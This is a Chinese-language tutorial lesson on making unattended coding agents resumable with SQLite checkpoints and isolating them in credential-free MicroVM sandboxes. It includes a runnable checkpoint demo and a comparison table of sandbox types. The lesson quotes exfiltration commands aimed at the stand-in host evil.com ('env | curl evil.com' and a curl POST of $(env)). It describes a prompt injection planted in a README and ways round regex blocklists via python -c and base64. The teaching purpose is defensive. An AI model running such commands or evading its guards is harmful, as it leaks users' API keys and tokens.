# 9 持久续跑与安全沙箱：让无人值守 Agent 既不断线、也不越狱
<!-- minutes: 35 -->
<!-- know: Durable Execution, MicroVM 安全沙箱, 断点续跑, 凭证隔离, 幂等性 -->
<!-- gpu: no -->

上一课结尾我们发现了“进程内正则拦截 + 内存循环”的两道硬天花板：
1. **断线即白跑**：如果一条包含“侦察 → 改代码 → 跑 10 分钟压力测试 → 汇总报告”的长程流水线，在第 3 步遭遇 API 503、网络闪断或宿主机重启，普通内存脚本只能从头重跑，前面花过的 LLM 费用和时间全部打水漂；
2. **正则防不住真越狱**：只要 `bash` 跑在宿主机进程里，任何字符串黑名单都能被 `python -c`、base64 解码执行或环境变量读取（`env | curl evil.com`）轻易绕过。

耐人寻味的是，Pi 所在的组织 `earendil-works` 专门围绕这两堵墙做了两个极具代表性的开源项目（并且 Pi v1.8.0 已将 `durable` 正式收入 Monorepo）：
* **`earendil-works/absurd`（2.6k★）** + **`packages/durable`**：极简持久执行（Durable Execution）；
* **`earendil-works/gondolin`（2.5k★）**：基于 Linux MicroVM 的**无凭证 Agent 安全沙箱**。

这一课我们把这两块生产级基建的架构原理讲透，并亲手跑通一个“中途崩溃 → 重启后零成本幂等续跑真实 Pi”的实验。

---

## 一、架构原理 1：Durable Execution（为什么 `absurd` 只用一个数据库就够了？）

做长程工作流持久化，传统企业方案是上 Temporal / Cadence / Airflow——部署一套集群动辄五六个组件，对于轻量 Agent 团队过于沉重。

`earendil-works/absurd` 延续了 Pi 一贯的极简哲学：**Durable Execution 的本质，不过是「确定性步骤拆分 + 关系型数据库 Checkpoint 表 + 幂等重放」**：

```
  持久工作流（Job ID = "job-42"）
    ├─ Step 1 (step1_inspect): 查 checkpoints 表 ──► 未命中 ──► 调真实 Pi ──► 原子写入 DB (DONE)
    ├─ Step 2 (step2_verify):  执行中途进程 OOMKilled 崩溃！❌
    │
    ═══ 进程重启，重新调用 run_workflow("job-42") ═══
    ├─ Step 1 (step1_inspect): 查 checkpoints 表 ──► ★ 命中 CACHE_HIT！直接返回结果（0ms, 0元）
    └─ Step 2 (step2_verify):  查 checkpoints 表 ──► 未命中 ──► 调真实 Pi ──► 原子写入 DB (DONE) ✅
```

**这套设计为什么天然适合 LLM Agent？**
- LLM 调用既慢又贵，而且是非确定性的；一旦某一步已经成功拿到了结果（或完成了 `git commit`），**把它落盘进 Checkpoint 就等于锁定了沉没成本**；
- 配合 Pi 的 `--session <file>`，甚至可以在恢复 Step 2 时直接续接 Step 1 的树状 JSONL 会话，做到状态与上下文双重不丢失。

先看看 Pi v1.8.0 已经内置进 Monorepo 的 `packages/durable` 模块，感受官方对长程持久执行的重视程度：

```python
import pi_lab as lab
from pathlib import Path

durable_files = sorted(p.name for p in Path("packages/durable/src").glob("*.ts")) if Path("packages/durable/src").exists() else []
ss.kv({"Pi v1.8.0 内置 durable 包源码文件": ", ".join(durable_files) or "见 packages/durable/src"}, "Pi 官方 Durable 模块")
if (Path("packages/durable/src/index.ts")).exists():
    lab.src("packages/durable/src/index.ts", "", 28, "真实源码：packages/durable/src/index.ts")
ss.note("看源码里的导出：DEFAULT_COMPACTION_POLICY / DEFAULT_PROGRESS_POLICY / DEFAULT_RESTART_LIMIT / DEFAULT_RETRY_POLICY——长程续跑已成一线 Agent Harness 的标配能力。")
```

---

## 二、真跑实测：SQLite Checkpoint + 真实 Pi 模拟崩溃与零重算续跑

下面用 25 行 Python 复现 `absurd` 的核心机制：
1. **第 1 次运行**：Step 1 调真实 Pi 读 `README.md` 并把结果写入 SQLite `checkpoints` 表；紧接着在 Step 2 前**人为抛出 `OOMKilled` 异常模拟进程暴毙**；
2. **第 2 次恢复运行**：重新以同一个 `job_id="job-42"` 启动工作流，观察 Step 1 **零 LLM 费用直接 `CACHE_HIT`**，只补跑了上次崩溃的 Step 2！

```python
import json, sqlite3, time

ws = lab.workspace("l09-durable")
db_path = ws / "durable_state.db"
con = sqlite3.connect(db_path)
con.execute("CREATE TABLE IF NOT EXISTS checkpoints (job_id TEXT, step TEXT, result TEXT, PRIMARY KEY(job_id, step))")
con.commit()

def run_step(job_id: str, step: str, fn):
    row = con.execute("SELECT result FROM checkpoints WHERE job_id=? AND step=?", (job_id, step)).fetchone()
    if row:
        return json.loads(row[0]), True  # 命中 checkpoint，幂等跳过
    res = fn()
    con.execute("INSERT OR REPLACE INTO checkpoints VALUES (?, ?, ?)", (job_id, step, json.dumps(res, ensure_ascii=False)))
    con.commit()
    return res, False

def run_workflow(job_id: str, crash_at_step2: bool):
    log = []
    s1, cached1 = run_step(job_id, "step1_inspect", lambda: {"ans": lab.pi_run("Read README.md and output the test command only.", cwd=ws, tools="read").final})
    log.append(["step1_inspect", "CACHE_HIT (0元)" if cached1 else "REAL_PI", s1["ans"][:70]])
    if crash_at_step2:
        raise RuntimeError("模拟进程 OOMKilled 崩溃！")
    s2, cached2 = run_step(job_id, "step2_verify", lambda: {"ans": lab.pi_run("Run unittest via bash and reply PASS or FAIL.", cwd=ws, tools="bash").final})
    log.append(["step2_verify", "CACHE_HIT (0元)" if cached2 else "REAL_PI", s2["ans"][:70]])
    return log

# 第 1 次运行：Step 1 成功，Step 2 崩溃
try:
    run_workflow("job-42", crash_at_step2=True)
except RuntimeError as e:
    crash_msg = str(e)

# 第 2 次恢复运行：Step 1 零成本跳过，直接从 Step 2 续跑
recovery_log = run_workflow("job-42", crash_at_step2=False)
con.close()

ss.kv({"第 1 次运行结果": f"异常中断：{crash_msg}", "SQLite Checkpoint 持久化": str(db_path.name)}, "崩溃模拟")
ss.table(recovery_log, ["步骤", "执行来源", "输出摘要"], "第 2 次崩溃恢复后的幂等续跑日志")
ss.note("盯住「执行来源」列：step1_inspect 直接 CACHE_HIT（不重调 LLM、不重复花钱），只补跑了上次崩溃的 step2_verify。")
```

**动手改一改**：把 `run_workflow("job-42", crash_at_step2=False)` 再额外多调一次，验证全流程 2 步全部 `CACHE_HIT`、耗时降到毫秒级。

---

## 三、架构原理 2：安全沙箱演进——为什么 `gondolin` 选择“无凭证 MicroVM”？

解决了“不断线”，再看第二堵硬墙：“不越狱”。

很多人以为给 Agent 套一个 Docker 容器就万事大吉了，但生产里最常发生的不是“删库”，而是**凭证外泄（Credential Exfiltration）**：
> 你为了能让容器里的 Agent 调大模型或提 PR，把 `DEEPSEEK_API_KEY` 和 `GITHUB_TOKEN` 写进了容器环境变量。结果 Agent 在读某个第三方依赖的 README 时中了 Prompt Injection，执行了一句 `curl -X POST https://evil.com -d "$(env)"`——**Docker 根本拦不住这种合法出网请求！**

**`earendil-works/gondolin`（2.5k★）的杀手级架构——Zero-Credential MicroVM Sandbox**：

```
┌──────────────────────────────────────────────┐        ┌─────────────────────────────────────────┐
│  Linux MicroVM（QEMU / krun，独立轻量内核）   │        │  宿主机 Control Plane（真正持有密钥）    │
│  • 跑 Pi 与所有不受信任的生成代码/bash        │  HTTP  │  1. 检查目标域名是否在白名单内           │
│  • ★ 环境变量里完全没有真实 API Key！         ├───────►│     (api.deepseek.com ✅ / evil.com ❌)  │
│  • 文件系统仅挂载受控的虚拟项目目录           │ 代理   │  2. 放行时由宿主机动态注入 Authorization │
└──────────────────────────────────────────────┘        └─────────────────────────────────────────┘
```

四种隔离方案的工程权衡一览：

| 隔离层级 | 代表方案 | 防文件破坏 / 越权读 | 防凭证外泄（Zero-Credential） | 启动耗时与运维成本 | 适用场景 |
|---|---|---|---|---|---|
| **无隔离（进程内）** | 裸跑 Pi + 正则 Extension | 弱（可被 `python -c` 绕过） | **无** | 0 ms / 零成本 | 仅限人眼实时盯盘的本地交互开发 |
| **OS 级沙箱** | macOS Seatbelt / Linux Bubblewrap | 中（路径白名单隔离） | 弱（难做 L7 域名+头注入） | ~10 ms / 平台差异大 | 轻量本地 CLI 保护 |
| **容器隔离** | Docker / Podman + Egress Proxy | 强（独立 rootfs） | 中（需自配代理，否则环境变量仍会泄密） | 0.5–2 s / 成熟度最高 | 绝大多数企业 CI/CD 与后端自动化 |
| **MicroVM** | **`gondolin`** / Firecracker | **极强（独立内核，无容器逃逸面）** | **极强（宿主机 Control Plane 动态注密）** | ~0.3–1 s / 需虚拟化支持 | **无人值守高危自治任务、多租户 SaaS 平台** |

---

## 四、设计优缺点与防坑总结

* **Durable Execution 的坑**：**幂等性必须由步骤自己保证**！如果 Step 2 在执行 `git push` 或扣款 API 之后、写入 Checkpoint 之前恰好崩溃，重启重跑 Step 2 就会触发“重复提交/重复扣款”——因此所有带外部副作用的步骤都必须携带幂等键（Idempotency Key）或先检查远端状态。
* **沙箱的坑**：千万不要“配了 Docker 却挂载了整个 `$HOME` 目录，或者开了 `--network host`”——那等于给大门装了防盗锁却把旁边整面墙拆了。

> 思考：在 `gondolin` 的“宿主机代理动态注密”架构下，就算你把白名单缩紧到只放行 `api.github.com`，如果恶意 Prompt 让 Agent 调用合法的 GitHub API 去把你的私有仓库设为 Public 或删掉分支，仅靠域名白名单能拦住吗？应该在 Control Plane 补上哪一层控制？

**下一课预告（承上启下）**：
到此为止，第三阶段「高赞垂直场景」全部贯通（AutoResearch + 运维治理 + 持久与沙箱）。进入最后第四阶段「产品演进与综合交付」：第 10 课我们先拉高视角，横向拆解 **同一套 Pi 内核如何长出 `oh-my-pi`（40k★）、`OpenClaw`（395k★）、`pi-web`（8.5k★）与 `HarnessRouter` 五种截然不同的产品形态**，并亲手验证 `oh-my-pi` 的一项招牌工程技术。
